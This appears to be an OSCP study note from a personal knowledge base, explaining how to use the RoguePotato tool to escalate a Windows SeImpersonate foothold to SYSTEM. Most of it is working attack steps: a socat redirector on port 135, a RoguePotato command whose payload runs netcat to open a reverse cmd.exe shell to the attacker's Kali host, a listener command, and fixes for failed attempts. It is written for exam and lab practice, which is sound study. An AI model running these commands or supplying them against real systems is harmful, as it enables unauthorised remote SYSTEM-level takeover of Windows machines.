---
tags: [oscp, privesc, windows, potato, roguepotato]
aliases: [RoguePotato]
---

# :LiVenetianMask: RoguePotato

Back to [[00 - Which Potato to Use]]

> [!note] JuicyPotato's successor for newer builds
> When JuicyPotato is patched (Server 2019 / Win10 1809+) but you still have SeImpersonate, RoguePotato revives the OXID-resolver trick by redirecting it through a **redirector you control on port 135**.

## When to use
- `SeImpersonatePrivilege` Enabled.
- **Server 2019 / Win10 1809+** where JuicyPotato fails.
- You can run a socat/redirector (your Kali) and the target can reach it, **or** you redirect locally.

## Mechanism (one line)
Forces the target's DCOM OXID resolution to a **fake OXID resolver** on `:135` that you control, capturing a SYSTEM token to impersonate.

## :LiDownload: What to download
- `RoguePotato.exe` (target)
- `socat` on Kali (redirector): `apt install socat`

## :LiListOrdered: Step-by-step

### 1. Start the redirector on Kali (port 135 → target 9999)
```bash
socat tcp-listen:135,reuseaddr,fork tcp:<TARGET_IP>:9999
```

### 2. On target, run RoguePotato pointing back at your resolver
```cmd
RoguePotato.exe -r <KALI_IP> -e "C:\Windows\Temp\nc.exe <KALI> 443 -e cmd.exe" -l 9999
```
- `-r` → your redirector (Kali) IP
- `-l 9999` → local OXID resolver port that the redirector forwards to
- `-e` → command to execute as SYSTEM

Catch the shell on `nc -lvnp 443`.

### Variant — fully local (no outbound 135 needed), newer RoguePotato
```cmd
RoguePotato.exe -r 127.0.0.1 -e "command" -l 9999
```
> [!note] Some exam networks block outbound 135. The local `-r 127.0.0.1` approach avoids needing the Kali redirector; test both.

## :LiTriangleAlert: Common errors & fixes

> [!bug] Hangs at `[*] Creating Rogue OXID resolver`
> The target can't reach your redirector on **135** (firewall/NAT). Use the `127.0.0.1` local variant, or confirm outbound 135 is allowed.

> [!bug] `DCOM authentication ... error`
> Make sure `socat` is actually listening on **135** on Kali and forwarding to the `-l` port you set. Port mismatch is the usual culprit.

> [!bug] Works but no reverse shell
> Standard checklist: listener up, correct Kali IP/port, full `nc.exe` path, outbound 443 open. Swap to add-admin if 443 is filtered.

> [!bug] Still failing on a very new build
> Try [[GodPotato]] (no redirector) or [[PrintSpoofer]] (if Spooler up). Those are simpler and often succeed where RoguePotato's networking is fiddly.

## :LiRefreshCw: Fallbacks
[[GodPotato]] (simplest modern) → [[PrintSpoofer]] → [[RottenPotato and EfsPotato|EfsPotato]].

## :LiLibrary: References
- RoguePotato (antonioCoco): `https://github.com/antonioCoco/RoguePotato`
- socat (preinstalled on Kali): `apt install socat`
- Background: `https://decoder.cloud/2020/05/11/no-more-juicypotato-old-story-welcome-roguepotato/`
